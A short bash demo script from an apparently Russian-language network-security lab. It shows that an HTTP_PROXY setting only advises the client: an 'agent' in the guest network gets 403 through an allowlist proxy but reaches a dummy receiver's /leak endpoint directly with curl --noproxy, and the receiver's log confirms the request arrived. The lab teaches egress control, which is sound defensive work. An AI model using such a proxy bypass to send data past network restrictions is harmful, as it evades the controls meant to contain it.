#!/usr/bin/env bash
# 3-4 / шаг 1: HTTP_PROXY — только совет клиенту: в обычной сети гостя агент идёт мимо прокси
# timeout: 120   (замер 2 с; лимит = 3 × замер + 90 с на возможную загрузку VM; demo.sh остановит шаг и приберёт)
. "$(dirname "$0")/../_meta/common/demo.sh"
. "$LAB_COMMON/netlab/netlab-demo.sh"
netlab_up            # стенд: прокси 10.77.2.1:8888 (allowlist: data.lab.test), фиктивный приёмник other.lab.test

say "Агент в сети гостя, http_proxy указывает на allowlist-прокси"
guest agent 'export http_proxy=http://10.77.2.1:8888
curl -sS -o /dev/null -w "через прокси: HTTP %{http_code}\n" http://other.lab.test:8081/leak
curl -sS --noproxy "*" http://other.lab.test:8081/leak'
note "прокси ответил 403, но curl --noproxy (как и сырой сокет) идёт напрямую — переменная ничего не запрещает"

say "Лог фиктивного приёмника other.lab.test: запрос дошёл"
guest root 'cat /run/netlab/other.log'
exit 0
